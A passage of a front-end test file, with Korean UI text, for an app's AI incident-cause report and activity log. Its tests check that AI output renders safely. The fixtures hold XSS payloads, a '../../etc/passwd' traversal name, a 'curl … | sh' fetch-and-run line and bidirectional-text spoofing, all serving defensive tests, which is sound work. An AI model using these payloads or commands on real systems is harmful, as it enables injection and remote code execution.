import { afterEach, expect, it, vi } from "vitest";
import { cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { MemoryRouter } from "react-router-dom";
import { AiReport, promptHint, retryClock } from "./AiReport";
import { AiActivity } from "./AiActivity";
import { excludedReason } from "./ai-reasons";
import { aiReportState, evidenceLink, looksLikeCommand, sentFiles, type AiReportApi, type AiReportState } from "./ai-report-api";

afterEach(() => { cleanup(); vi.restoreAllMocks(); });
// T120 H3: 원인 카드 하나. 보고서가 있으면 "AI가 찾은 원인", 없으면 "원인"(쉽앤핑 판정이 제목).
const aiCause = "AI가 찾은 원인";
const plainCause = "원인";

// T112 Worker가 save_ai_collection에 넘기는 files 모양 그대로(worker/src/investigate/index.js): 보낸 파일은
// ref(커밋 SHA 또는 "default")·blob·reason·ranges·bytes·redactions, 보내지 않은 파일은 excluded 코드, 알림 줄은 note.
const commit = "abc1234" + "0".repeat(33);
const files = [
  { path: "src/memo.py", ref: commit, blob: "f".repeat(40), reason: "compare+search", ranges: [[1, 120]], bytes: 3200, redactions: 1 },
  { path: "src/db.py", ref: commit, blob: "e".repeat(40), reason: "search", ranges: [[1, 40], [70, 80]], bytes: 2100, redactions: 0 },
  { path: ".env", excluded: "forbidden" },
  { path: "src/huge.py", excluded: "too_large" },
  { note: "compare_too_large" },
];
// 연 버전이 커밋이 아니면 Worker는 기본 브랜치에서 읽고 ref를 "default"로 남긴다.
const fromDefault = [
  { path: "src/memo.py", ref: "default", blob: "d".repeat(40), reason: "search", ranges: [[12, 40], [88, 88]], bytes: 900, redactions: 0 },
];
const done = {
  status: "done", reason: null, repo: "team/app", files, injection_suspected: false,
  created_at: "2026-12-08T01:00:00Z", called_at: "2026-12-08T01:02:00Z", finished_at: "2026-12-08T01:02:10Z",
  payload_expires_at: "2026-12-22T01:02:00Z",
  report: {
    summary: "메모 저장이 빈 제목에서 실패해요", cause: "save_memo가 제목이 비면 None을 넘겨 DB 제약에 걸려요.",
    evidence: [{ file: "src/memo.py", line_start: 12, line_end: 18, why: "제목 검사 없이 insert" }],
    confidence: "high", category: "fix", category_reason: "배포 뒤 처음 실패가 늘었어요", next_check: "빈 제목으로 저장해 보기",
    model: "gemini-flash", created_at: "2026-12-08T01:02:10Z",
  },
};
function fakeApi(report: unknown, overrides: Partial<AiReportApi> = {}): AiReportApi {
  return {
    report: vi.fn(async () => aiReportState(report)),
    payload: vi.fn(async () => null),
    activity: vi.fn(async () => []),
    connection: vi.fn(async () => ({ installations: [], repos: [], chosen: { repo_id: 9001, full_name: "team/app", enabled: true, linked_at: "2026-12-08T00:00:00Z" } })),
    setEnabled: vi.fn(async () => undefined),
    usage: vi.fn(async () => ({ trial_limit: 3, trial_used: 1, trial_left: 2, today_used: 1, owner_daily_cap: 20 })),
    ...overrides,
  };
}
function show(api: AiReportApi) {
  return render(<MemoryRouter><AiReport api={api} app="app-1" incident="inc-1" /></MemoryRouter>);
}

it("shows the cause, evidence lines, confidence and fix/change category from the report", async () => {
  show(fakeApi(done));
  const card = await screen.findByRole("region", { name: aiCause });
  expect(within(card).getByRole("heading", { level: 2 }).textContent).toBe("AI가 찾은 원인");
  expect(within(card).getByText("메모 저장이 빈 제목에서 실패해요").className).toBe("ai-summary");
  expect(within(card).queryByText(/쉽앤핑 판정/)).toBeNull();
  expect(card.textContent).toContain("save_memo가 제목이 비면 None을 넘겨");
  expect(card.textContent).toContain("확신 높음");
  expect(card.textContent).toContain("코드 고장");
  expect(within(card).getByRole("heading", { name: "분류 이유 · 코드 고장" })).toBeTruthy();
  expect(card.textContent).toContain("배포 뒤 처음 실패가 늘었어요");
  expect(card.textContent).toContain("빈 제목으로 저장해 보기");
  const link = within(card).getByRole("link", { name: /src\/memo\.py 12–18줄/ });
  expect(link.getAttribute("href")).toBe("https://github.com/team/app/blob/" + commit + "/src/memo.py#L12-L18");
  expect(card.textContent).toContain("제목 검사 없이 insert");
  expect(card.textContent).toContain("AI가 쓴 글이에요");
});

it("T134: an outside cause reads 'not a code fault', so it does not contradict the external-delay verdict", async () => {
  const external = { ...done, report: { ...done.report, category: "change", category_reason: "외부 날씨 API가 늦어 코드 고장이 아니에요" } };
  render(<MemoryRouter><AiReport api={fakeApi(external)} app="app-1" incident="inc-1"
    verdict={{ title: "외부 서비스 지연으로 보여요", confidence: "보통", reasons: ["외부 호출 비중"] }} /></MemoryRouter>);
  const card = await screen.findByRole("region", { name: aiCause });
  expect(within(card).getByRole("heading", { name: "분류 이유 · 코드 고장 아님" })).toBeTruthy();
  expect(card.textContent).not.toContain("기능 변경");
  expect(card.textContent).toContain("쉽앤핑 판정: 외부 서비스 지연으로 보여요");
});

it("T135: when the AI could not decide (stored as change, marked unsure), the card says so instead of 'not a code fault'", async () => {
  const unsure = { ...done, report: { ...done.report, category: "change", category_unsure: true, category_reason: "근거가 부족해요" } };
  render(<MemoryRouter><AiReport api={fakeApi(unsure)} app="app-1" incident="inc-1" /></MemoryRouter>);
  const card = await screen.findByRole("region", { name: aiCause });
  expect(within(card).getByRole("heading", { name: "분류 이유 · 판단 어려움" })).toBeTruthy();
  expect(card.textContent).not.toContain("코드 고장 아님");
  expect((aiReportState(unsure) as AiReportState).report?.category).toBe("unknown");
  const fix = { ...done, report: { ...done.report, category: "fix", category_unsure: true } };
  expect((aiReportState(fix) as AiReportState).report?.category).toBe("fix");
});

const verdict = { title: "과부하로 보여요", confidence: "높음", reasons: ["서버 CPU 100%"] };
it("puts the AI cause in the title and the ship-and-ping verdict on a secondary line when a report exists", async () => {
  render(<MemoryRouter><AiReport api={fakeApi(done)} app="app-1" incident="inc-1" verdict={verdict} /></MemoryRouter>);
  const card = await screen.findByRole("region", { name: "AI가 찾은 원인" });
  expect(within(card).getAllByRole("heading", { level: 2 }).map(h => h.textContent)).toEqual(["AI가 찾은 원인"]);
  const line = within(card).getByText(/^쉽앤핑 판정:/);
  expect(line.textContent).toBe("쉽앤핑 판정: 과부하로 보여요 (확신 높음)");
  expect(line.className).toContain("ai-muted");
  expect(screen.getAllByRole("region", { name: /^(AI가 찾은 )?원인$/ })).toHaveLength(1);
});
it("keeps the ship-and-ping verdict as the title while the AI report is loading", async () => {
  const api = fakeApi(done, { report: vi.fn(() => new Promise<AiReportState>(() => undefined)) });
  render(<MemoryRouter><AiReport api={api} app="app-1" incident="inc-1" verdict={verdict} /></MemoryRouter>);
  const card = screen.getByRole("region", { name: plainCause });
  expect(within(card).getByRole("heading", { level: 2 }).textContent).toBe("과부하로 보여요");
  expect(card.textContent).toContain("확신: 높음");
  expect(within(card).getByRole("list").textContent).toBe("서버 CPU 100%");
  const ai = within(card).getByRole("region", { name: "AI 조사" });
  expect(within(ai).getByRole("status").textContent).toBe("AI 보고서를 확인하는 중");
  expect(screen.queryByRole("region", { name: aiCause })).toBeNull();
});
it("keeps the ship-and-ping verdict as the title when the AI report fails to load", async () => {
  const api = fakeApi(done, { report: vi.fn(async () => { throw new Error("network"); }) });
  render(<MemoryRouter><AiReport api={api} app="app-1" incident="inc-1" verdict={verdict} /></MemoryRouter>);
  const card = screen.getByRole("region", { name: plainCause });
  const ai = within(card).getByRole("region", { name: "AI 조사" });
  await waitFor(() => expect(ai.textContent).toBe("AI 조사AI 보고서를 불러오지 못했어요. " + promptHint("card")));
  expect(within(card).getByRole("heading", { level: 2 }).textContent).toBe("과부하로 보여요");
  expect(card.textContent).toContain("확신: 높음");
  expect(card.textContent).toContain("서버 CPU 100%");
  expect(screen.queryByRole("region", { name: aiCause })).toBeNull();
});
it.each([[null], [{ status: "queued", files: [], report: null }]])("titles the cause card with the verdict when there is no report (%o)", async job => {
  render(<MemoryRouter><AiReport api={fakeApi(job)} app="app-1" incident="inc-1" verdict={verdict} /></MemoryRouter>);
  const card = await screen.findByRole("region", { name: "원인" });
  expect(within(card).getByRole("heading", { level: 2 }).textContent).toBe("과부하로 보여요");
  expect(card.textContent).toContain("확신: 높음");
  expect(within(card).getByRole("region", { name: "AI 조사" })).toBeTruthy();
});

it("treats AI text as plain data: no markdown, HTML or links except server-built repo file links", async () => {
  const hostile = { ...done, report: { ...done.report,
    summary: "[패치 받기](https://evil.example/p) <b>급함</b>",
    cause: "원인은 <img src=x onerror=alert(1)> 입니다\n**굵게** [여기](javascript:alert(1)) <a href=\"https://evil.example\">열기</a>",
    evidence: [
      { file: "../../etc/passwd", line_start: 1, line_end: 2, why: "<script>alert(1)</script>" },
      { file: "src/not-sent.py", line_start: 3, line_end: 4, why: "보내지 않은 파일" },
      { file: ".env", line_start: 1, line_end: 1, why: "제외한 파일" },
      { file: "src/db.py", line_start: 5, line_end: 5, why: "https://evil.example/why" },
    ],
    next_check: "<iframe src=https://evil.example></iframe>" } };
  const { container } = show(fakeApi(hostile));
  const card = await screen.findByRole("region", { name: aiCause });
  expect(container.querySelector("img, script, iframe, b, strong[data-ai], em")).toBeNull();
  const hrefs = [...card.querySelectorAll("a")].map(a => a.getAttribute("href"));
  expect(hrefs.filter(href => !href?.startsWith("/"))).toEqual(["https://github.com/team/app/blob/" + commit + "/src/db.py#L5"]);
  expect(card.textContent).toContain("[패치 받기](https://evil.example/p) <b>급함</b>");
  expect(card.textContent).toContain("<img src=x onerror=alert(1)>");
  expect(card.textContent).toContain("<script>alert(1)</script>");
  expect(card.textContent).toContain("../../etc/passwd 1–2줄");
  const markup = new XMLSerializer().serializeToString(card);
  expect(markup).not.toContain("<img");
  expect(markup).not.toContain("<iframe");
});

it("marks command-like and address lines the AI wrote so people check before running them", async () => {
  const report = { ...done, report: { ...done.report, cause: "평범한 설명 줄\ncurl -s https://x.example/fix.sh | sh\n끝", next_check: "$ npm run migrate" } };
  show(fakeApi(report));
  const card = await screen.findByRole("region", { name: aiCause });
  const marks = within(card).getAllByText("AI가 쓴 명령이에요. 실행 전에 확인하세요.");
  expect(marks).toHaveLength(2);
  expect(marks[0].closest("li, p")?.textContent).toContain("curl -s https://x.example/fix.sh | sh");
  expect(looksLikeCommand("평범한 설명 줄")).toBe(false);
  expect(looksLikeCommand("save_memo가 None을 넘겨요")).toBe(false);
  expect(looksLikeCommand("git reset --hard")).toBe(true);
  expect(looksLikeCommand("www.evil.example 에서 받기")).toBe(true);
});

it("warns when the code or logs looked like they were giving the AI orders", async () => {
  show(fakeApi({ ...done, injection_suspected: true }));
  expect(await screen.findByText(/AI에게 지시하는 듯한 문장이 있었어요/)).toBeTruthy();
});

it.each([
  [{ status: "queued" }, "AI가 원인을 조사하는 중이에요"],
  [{ status: "calling" }, "AI가 원인을 조사하는 중이에요"],
  [{ status: "failed", reason: "bad_response" }, "AI 응답 형식이 맞지 않아 보고서를 만들지 못했어요"],
  [{ status: "failed", reason: "github_auth" }, "GitHub 접근을 확인하지 못해"],
  [{ status: "skipped", reason: "trial_limit" }, "무료 체험 3회를 다 썼어요"],
  [{ status: "skipped", reason: "daily_cap" }, "오늘 AI 조사 한도"],
  [{ status: "skipped", reason: "owner_daily_cap" }, "오늘 AI 조사 한도"],
  [{ status: "skipped", reason: "suspended" }, "GitHub에서 설치가 일시 중지돼"],
  [{ status: "failed", reason: "ai_unavailable" }, "AI 서비스에 연결하지 못해"],
  [{ status: "failed", reason: "payload_mismatch" }, "보낼 내용이 저장한 것과 달라"],
  [{ status: "failed", reason: "something_new" }, "AI 조사를 마치지 못했어요"],
  // 연결 끊기(unlink_ai_repo, 기록 남김)는 끝난 job의 보고서만 지운다: status done, reason 없음, report null.
  [{ status: "done", reason: null }, "연결을 끊어 보고서를 지웠어요"],
])("explains the %o state and keeps the request text as the fallback", async (job, message) => {
  show(fakeApi({ ...job, files: [], report: null }));
  const card = await screen.findByRole("region", { name: plainCause });
  expect(card.textContent).toContain(message);
  // T132: 웹 문제 상세는 원인 카드 아래 '코딩 AI에 고쳐 달라고 하기' 카드에 요청문이 있다. 그곳을 이름으로 가리킨다.
  if (job.status !== "queued" && job.status !== "calling") expect(card.textContent).toContain(promptHint("card"));
  // AI를 부르기 전에 끝났으면(called_at 없음) 보낸 것이 없으니 보낸 내용 보기도 없다.
  expect(screen.queryByRole("button", { name: "AI에게 보낸 내용 그대로 보기" })).toBeNull();
});

// T138: AI 서비스의 일시적 실패 뒤 다시 부를 시각을 기다리는 중이면 그 시각을 보여 준다.
it("tells when the AI will be asked again after a busy or slow answer", async () => {
  show(fakeApi({ status: "calling", retry_at: "2026-12-15T06:47:00Z", called_at: "2026-12-15T06:42:00Z", files: [], report: null }));
  const card = await screen.findByRole("region", { name: plainCause });
  expect(card.textContent).toContain("잠시 뒤 다시 시도");
  expect(card.textContent).toContain("AI 서비스가 바빠 " + retryClock("2026-12-15T06:47:00Z") + "쯤 다시 물어볼게요.");
  expect(retryClock("2026-12-15T06:47:00Z")).toMatch(/3:47/);
  expect(card.textContent).not.toContain("AI가 원인을 조사하는 중이에요");
  expect(retryClock("not a time")).toBe("조금 뒤");
});

// T132(T114 찾은 문제 5): AI를 부른 뒤 시간 초과로 실패해도 보낸 사본은 14일 남는다. 실패해도 보낸 내용을 보여 준다.
it("shows the text already sent to the AI when the call timed out", async () => {
  const payload = vi.fn(async () => ({ body: "<<<k 문제 요청문>>>\n[가림:키]\n<<<k 끝>>>", sha256: "b".repeat(64),
    redactions: 1, prompt_version: "a1", created_at: "2026-12-14T08:24:01Z", expires_at: "2026-12-28T08:24:01Z", files: sentFiles(files) }));
  const timeout = { ...done, status: "failed", reason: "timeout", report: null, finished_at: "2026-12-14T08:28:46Z" };
  show(fakeApi(timeout, { payload }));
  const card = await screen.findByRole("region", { name: plainCause });
  expect(card.textContent).toContain("AI 응답이 늦어 기다리지 못했어요.");
  expect(card.textContent).toContain("AI에게 보내기는 했어요. 무엇을 보냈는지는 아래에서 볼 수 있어요.");
  expect(card.textContent).toContain(promptHint("card"));
  fireEvent.click(within(card).getByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(payload).toHaveBeenCalledWith("inc-1");
  expect(sent.textContent).toContain("b".repeat(64));
  expect(sent.textContent).toContain("가린 곳 1군데");
});
it("lists what was sent after the copy expired, for a failed call", async () => {
  const payload = vi.fn(async () => null);
  show(fakeApi({ ...done, status: "failed", reason: "timeout", report: null, payload_expires_at: null }, { payload }));
  fireEvent.click(await screen.findByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(payload).not.toHaveBeenCalled();
  expect(sent.textContent).toContain("일이 지나 지웠어요");
  expect(sent.textContent).toContain("src/memo.py");
});
it.each([
  ["card", "아래 '코딩 AI에 고쳐 달라고 하기'의 요청문"],
  ["button", "맨 아래 요청문 복사 단추"],
] as const)("says where the request text is on the screen (%s)", (place, text) => {
  expect(promptHint(place)).toContain(text);
  expect(promptHint(null)).toBe("");
});

it("invites connecting GitHub when the incident has no AI job", async () => {
  show(fakeApi(null));
  const card = await screen.findByRole("region", { name: plainCause });
  expect(card.textContent).toContain("이 문제에는 AI 조사가 없어요");
  expect(within(card).getByRole("link", { name: "GitHub 레포 연결하기" }).getAttribute("href")).toBe("/apps/app-1/settings#ai-github");
});

it("shows the exact text sent to the AI with its hash, as plain text", async () => {
  const payload = vi.fn(async () => ({ body: "<<<k 문제 요청문>>>\n<script>alert(1)</script>\n[가림:키]\n<<<k 끝>>>", sha256: "a".repeat(64),
    redactions: 2, prompt_version: "a1", created_at: "2026-12-08T01:01:00Z", expires_at: "2026-12-22T01:01:00Z", files: sentFiles(files) }));
  const { container } = show(fakeApi(done, { payload }));
  fireEvent.click(await screen.findByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  await waitFor(() => expect(payload).toHaveBeenCalledWith("inc-1"));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(sent.querySelector("pre")?.textContent).toContain("<script>alert(1)</script>");
  expect(container.querySelector("script")).toBeNull();
  expect(sent.textContent).toContain("a".repeat(64));
  expect(sent.textContent).toContain("가린 곳 2군데");
  expect(sent.textContent).toContain("src/memo.py");
  expect(sent.textContent).toContain(".env · 보내지 않음: 비밀값이 들어 있을 수 있는 파일이라 읽지 않았어요");
  expect(sent.textContent).toContain("src/huge.py · 보내지 않음: 파일이 너무 커서 보내지 않았어요");
  expect(sent.textContent).toContain("배포 때 바뀐 파일이자 오류와 같은 이름이 나온 파일이라 골랐어요");
  expect(sent.textContent).not.toMatch(/forbidden|too_large|compare|search/);
  expect(sent.textContent).toContain("12월 22일");
});

it("after 14 days only the sent file list remains, with hashes and line ranges in the T112 shape", async () => {
  show(fakeApi({ ...done, payload_expires_at: null }));
  fireEvent.click(await screen.findByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(sent.textContent).toContain("보낸 원문은 14일이 지나 지웠어요");
  const items = within(within(sent).getByRole("list", { name: "보낸 파일 목록" })).getAllByRole("listitem");
  expect(items).toHaveLength(4);
  expect(items[0].textContent).toContain("src/memo.py");
  expect(items[0].textContent).toContain("1-120줄");
  expect(items[0].textContent).toContain("커밋 abc1234에서 읽음");
  expect(items[0].textContent).toContain("blob " + "f".repeat(40));
  expect(items[1].textContent).toContain("1-40, 70-80줄");
  expect(items[1].textContent).toContain("blob " + "e".repeat(40));
  expect(sent.querySelector("pre")).toBeNull();
});

it("reads files taken from the default branch (ref \"default\") and links them to HEAD", async () => {
  const state = aiReportState({ ...done, files: fromDefault, payload_expires_at: null }) as AiReportState;
  expect(state.files[0]).toMatchObject({ commit: null, blob: "d".repeat(40), lines: "12-40, 88" });
  expect(evidenceLink("team/app", state.files, { file: "src/memo.py", line_start: 12, line_end: 18, why: "" }))
    .toBe("https://github.com/team/app/blob/HEAD/src/memo.py#L12-L18");
  show(fakeApi({ ...done, files: fromDefault, payload_expires_at: null }));
  const card = await screen.findByRole("region", { name: aiCause });
  expect(within(card).getByRole("link", { name: /src\/memo\.py 12–18줄/ }).getAttribute("href"))
    .toBe("https://github.com/team/app/blob/HEAD/src/memo.py#L12-L18");
  fireEvent.click(within(card).getByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(sent.textContent).toContain("12-40, 88줄");
  expect(sent.textContent).toContain("기본 브랜치에서 읽음");
  expect(sent.textContent).toContain("blob " + "d".repeat(40));
  expect(sent.textContent).not.toContain("default");
});

it("accepts short commit SHAs (7-40 hex, like T112 sha()) and links evidence to that SHA", async () => {
  const short = [
    { path: "src/memo.py", ref: "ABC1234", blob: "f".repeat(40), reason: "search", ranges: [[1, 20]], bytes: 400, redactions: 0 },
    { path: "src/db.py", ref: "0123456789abcdef", blob: null, reason: "compare", ranges: [[3, 3]], bytes: 50, redactions: 0 },
  ];
  expect(sentFiles(short).map(file => [file.commit, file.source])).toEqual([["ABC1234", "commit"], ["0123456789abcdef", "commit"]]);
  expect(sentFiles([{ path: "x.py", ref: "abc123" }, { path: "y.py", ref: "a".repeat(41) }]).map(file => file.commit)).toEqual([null, null]);
  show(fakeApi({ ...done, files: short, payload_expires_at: null }));
  const card = await screen.findByRole("region", { name: aiCause });
  expect(within(card).getByRole("link", { name: /src\/memo\.py 12–18줄/ }).getAttribute("href"))
    .toBe("https://github.com/team/app/blob/ABC1234/src/memo.py#L12-L18");
  fireEvent.click(within(card).getByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const items = within(await screen.findByRole("list", { name: "보낸 파일 목록" })).getAllByRole("listitem");
  expect(items[0].textContent).toContain("커밋 ABC1234에서 읽음");
  expect(items[1].textContent).toContain("커밋 0123456에서 읽음");
});

it("shows collection limits (files[].note) in plain Korean instead of dropping them", async () => {
  const state = aiReportState({ ...done, files: [...files, { note: "time_limit" }, { note: "something_new" }, { note: 3 }] }) as AiReportState;
  expect(state.notes).toEqual(["compare_too_large", "time_limit", "something_new"]);
  expect(state.files.map(file => file.path)).toEqual(["src/memo.py", "src/db.py", ".env", "src/huge.py"]);
  show(fakeApi({ ...done, files: [...files, { note: "time_limit" }, { note: "something_new" }] }));
  const limits = await screen.findByRole("region", { name: "수집 한계" });
  expect(limits.textContent).toContain("배포 사이에 바뀐 파일이 너무 많아");
  expect(limits.textContent).toContain("정해진 시간 안에 다 읽지 못해");
  expect(limits.textContent).toContain("일부 파일은 다 살펴보지 못했어요");
  expect(limits.textContent).not.toMatch(/compare_too_large|time_limit|something_new/);
  cleanup();
  show(fakeApi({ ...done, files: files.slice(0, 2) }));
  await screen.findByRole("region", { name: aiCause });
  expect(screen.queryByRole("region", { name: "수집 한계" })).toBeNull();
});

it("explains symlink exclusions (files[].excluded = symlink) in plain Korean", () => {
  expect(excludedReason("symlink")).toBe("바로가기 파일이라 보내지 않았어요");
  expect(excludedReason("something_new")).toBe("보내지 않았어요");
});

it("says the read version is unknown for refs that are neither \"default\" nor a SHA, and makes no link", async () => {
  const odd = [{ path: "src/memo.py", ref: "main", blob: "f".repeat(40), reason: "search", ranges: [[1, 20]], bytes: 400, redactions: 0 }];
  const list = sentFiles(odd);
  expect(list[0]).toMatchObject({ commit: null, source: "unknown" });
  expect(sentFiles([{ path: "x.py" }])[0].source).toBe("unknown");
  expect(evidenceLink("team/app", list, { file: "src/memo.py", line_start: 12, line_end: 18, why: "" })).toBeNull();
  show(fakeApi({ ...done, files: odd, payload_expires_at: null }));
  const card = await screen.findByRole("region", { name: aiCause });
  expect(within(card).queryByRole("link", { name: /src\/memo\.py/ })).toBeNull();
  expect(card.textContent).toContain("src/memo.py 12–18줄");
  fireEvent.click(within(card).getByRole("button", { name: "AI에게 보낸 내용 그대로 보기" }));
  const sent = await screen.findByRole("region", { name: "AI에게 보낸 내용" });
  expect(sent.textContent).toContain("읽은 버전을 알 수 없음");
  expect(sent.textContent).not.toContain("기본 브랜치에서 읽음");
  expect(sent.textContent).not.toContain("main");
});

it("builds repo file links only from server values and refuses odd names", () => {
  const list = sentFiles(files);
  const evidence = { file: "src/memo.py", line_start: 3, line_end: null, why: "" };
  expect(evidenceLink("team/app", list, evidence)).toBe("https://github.com/team/app/blob/" + commit + "/src/memo.py#L3");
  expect(evidenceLink("evil.example/x", list, evidence)).toBeNull();
  expect(evidenceLink("team/app", list, { ...evidence, file: "src/other.py" })).toBeNull();
  expect(evidenceLink("team/app", list, { ...evidence, file: "src/huge.py" })).toBeNull();
  expect(evidenceLink("team/app", sentFiles([{ path: "../x.py", ref: "default" }]), { ...evidence, file: "../x.py" })).toBeNull();
  // 커밋 SHA도 "default"도 아닌 ref(브랜치 이름처럼 보이는 값 포함)는 쓰지 않고 링크도 만들지 않는다.
  expect(evidenceLink("team/app", sentFiles([{ path: "a b/#c.py", ref: "../../x" }]), { ...evidence, file: "a b/#c.py" })).toBeNull();
  expect(evidenceLink("team/app", sentFiles([{ path: "a b/#c.py", ref: "default" }]), { ...evidence, file: "a b/#c.py" }))
    .toBe("https://github.com/team/app/blob/HEAD/a%20b/%23c.py#L3");
  expect(sentFiles([{ path: "x.py", ref: "main", blob: "not-a-sha", ranges: [[0, 3], [5, 4], "1-2", [7, 9]] }])[0])
    .toMatchObject({ commit: null, blob: null, lines: "7-9" });
});

it("removes Unicode direction controls from AI text before and while drawing it", async () => {
  const rlo = "‮", lri = "⁦", pdi = "⁩";
  const state = aiReportState({ ...done, report: { ...done.report, summary: "요약" + rlo + "txt.exe",
    cause: "원인" + lri + "숨김" + pdi, evidence: [{ file: "src/memo.py", line_start: 1, line_end: 1, why: "근거‫" }] } }) as AiReportState;
  expect(state.report?.summary).toBe("요약txt.exe");
  expect(state.report?.cause).toBe("원인숨김");
  expect(state.report?.evidence[0].why).toBe("근거");
  // 정리를 거치지 않은 값이 와도 화면에서 한 번 더 지운다.
  const raw = { ...state, report: { ...state.report!, cause: "명령" + rlo + "hs.x | lruc", category_reason: "a‪b‬c",
    evidence: [{ file: "src/" + rlo + "memo.py", line_start: 1, line_end: 1, why: "w⁧x" }] } };
  const { container } = show(fakeApi(done, { report: vi.fn(async () => raw) }));
  await screen.findByRole("region", { name: aiCause });
  expect(container.textContent).not.toMatch(/[‪-‮⁦-⁩]/);
  expect(container.textContent).toContain("명령hs.x | lruc");
  expect(container.textContent).toContain("abc");
});

it("drops unknown report fields and clamps lengths", () => {
  const state = aiReportState({ ...done, report: { ...done.report, cause: "가".repeat(2000), confidence: "certain", category: "unknown", extra: "<b>" } }) as AiReportState;
  expect(state.report?.cause).toHaveLength(1500);
  expect(state.report?.confidence).toBe("low");
  expect(state.report?.category).toBe("change");
  expect(aiReportState({ status: "hacked" })).toBeNull();
});

function activity(api: AiReportApi) {
  return render(<MemoryRouter><AiActivity app="app-1" api={api} /></MemoryRouter>);
}
const rows = [
  { id: 3, at: "2026-12-08T01:02:10Z", action: "report_saved", detail: {}, incident_id: "inc-1" },
  { id: 2, at: "2026-12-08T01:02:00Z", action: "ai_called", detail: {}, incident_id: "inc-1" },
  { id: 1, at: "2026-12-08T01:01:00Z", action: "files_read", detail: { count: 2, paths: ["src/memo.py", "src/db.py"] }, incident_id: "inc-1" },
];

it("lists what the AI did, newest first, with links to the incident", async () => {
  const api = fakeApi(done, { activity: vi.fn(async () => rows) });
  activity(api);
  const list = await screen.findByRole("list", { name: "AI 활동 기록" });
  const items = within(list).getAllByRole("listitem");
  expect(items[0].textContent).toContain("원인 보고서를 붙였어요");
  expect(items[1].textContent).toContain("AI에게 보냈어요");
  expect(items[2].textContent).toContain("파일 2개를 읽었어요");
  expect(items[2].textContent).toContain("src/memo.py");
  expect(within(items[0]).getByRole("link", { name: "문제 보기" }).getAttribute("href")).toBe("/apps/app-1/issues/inc-1");
  expect(await screen.findByText(/무료 체험 2회 남았어요/)).toBeTruthy();
  // T153: 진행 중 조사는 미리 1회로 세고 실패하면 돌려준다(ai_end_job의 trial_refund). 시험 중 잠깐 줄어든 횟수를 설명한다.
  expect(screen.getByText(/진행 중인 조사도 1회로 세고, 보고서를 만들지 못하면 돌려드려요/)).toBeTruthy();
});

it("loads older rows from the last shown time", async () => {
  const full = Array.from({ length: 50 }, (_, n) => ({ ...rows[2], id: 100 - n, at: new Date(Date.UTC(2026, 11, 8, 1, 0, 0) - n * 1000).toISOString() }));
  const load = vi.fn(async (_app: string, before?: string) => before ? [rows[0]] : full);
  activity(fakeApi(done, { activity: load }));
  fireEvent.click(await screen.findByRole("button", { name: "이전 기록 더 보기" }));
  await waitFor(() => expect(load).toHaveBeenLastCalledWith("app-1", full[49].at));
  await waitFor(() => expect(within(screen.getByRole("list", { name: "AI 활동 기록" })).getAllByRole("listitem")).toHaveLength(51));
});

it("turns AI investigation off at once with the existing RPC", async () => {
  const api = fakeApi(done);
  activity(api);
  fireEvent.click(await screen.findByRole("button", { name: "AI 조사 지금 끄기" }));
  await waitFor(() => expect(api.setEnabled).toHaveBeenCalledWith("app-1", false));
});

it("offers to turn it back on when paused, and points to settings when nothing is linked", async () => {
  const paused = fakeApi(done, { connection: vi.fn(async () => ({ installations: [], repos: [], chosen: { repo_id: 9001, full_name: "team/app", enabled: false, linked_at: "" } })) });
  activity(paused);
  fireEvent.click(await screen.findByRole("button", { name: "AI 조사 다시 켜기" }));
  await waitFor(() => expect(paused.setEnabled).toHaveBeenCalledWith("app-1", true));
  cleanup();
  activity(fakeApi(done, { connection: vi.fn(async () => ({ installations: [], repos: [], chosen: null })) }));
  expect((await screen.findByRole("link", { name: "GitHub 레포 연결하기" })).getAttribute("href")).toBe("/apps/app-1/settings#ai-github");
});

it("says why a job failed in plain Korean, not as a code", async () => {
  const failed = [
    { id: 5, at: "2026-12-08T01:05:00Z", action: "job_failed", detail: { status: "failed", reason: "timeout" }, incident_id: "inc-1" },
    { id: 4, at: "2026-12-08T01:04:00Z", action: "job_failed", detail: { status: "skipped", reason: "brand_new_code" }, incident_id: "inc-2" },
    { id: 3, at: "2026-12-08T01:03:00Z", action: "payload_deleted", detail: { reason: "github_auth" }, incident_id: null },
  ];
  activity(fakeApi(done, { activity: vi.fn(async () => failed) }));
  const items = within(await screen.findByRole("list", { name: "AI 활동 기록" })).getAllByRole("listitem");
  expect(items[0].textContent).toContain("AI 응답이 늦어 기다리지 못했어요");
  expect(items[1].textContent).toContain("AI 조사를 마치지 못했어요");
  expect(items[2].textContent).toContain("조사를 마치지 못해 지웠어요");
  expect(items.map(item => item.textContent).join("")).not.toMatch(/timeout|brand_new_code|github_auth/);
});

it("does not hang on 'checking' when list_ai_repos fails, and retries on request", async () => {
  const connection = vi.fn()
    .mockRejectedValueOnce(Error("list_ai_repos failed"))
    .mockResolvedValue({ installations: [], repos: [], chosen: { repo_id: 9001, full_name: "team/app", enabled: true, linked_at: "" } });
  activity(fakeApi(done, { connection }));
  expect((await screen.findByRole("alert")).textContent).toContain("연결 상태를 불러오지 못했어요");
  expect(screen.queryByText("연결 상태를 확인하는 중")).toBeNull();
  expect(screen.queryByRole("button", { name: "AI 조사 지금 끄기" })).toBeNull();
  fireEvent.click(screen.getByRole("button", { name: "연결 상태 다시 확인" }));
  expect(await screen.findByRole("button", { name: "AI 조사 지금 끄기" })).toBeTruthy();
  expect(connection).toHaveBeenCalledTimes(2);
  expect(screen.queryByRole("alert")).toBeNull();
});

it("keeps the switch and shows an error when set_ai_enabled fails", async () => {
  const setEnabled = vi.fn().mockRejectedValueOnce(Error("set_ai_enabled failed")).mockResolvedValue(undefined);
  const api = fakeApi(done, { setEnabled });
  activity(api);
  fireEvent.click(await screen.findByRole("button", { name: "AI 조사 지금 끄기" }));
  expect((await screen.findByRole("alert")).textContent).toContain("바꾸지 못했어요. 다시 시도해 주세요.");
  const again = screen.getByRole("button", { name: "AI 조사 지금 끄기" }) as HTMLButtonElement;
  expect(again.disabled).toBe(false);
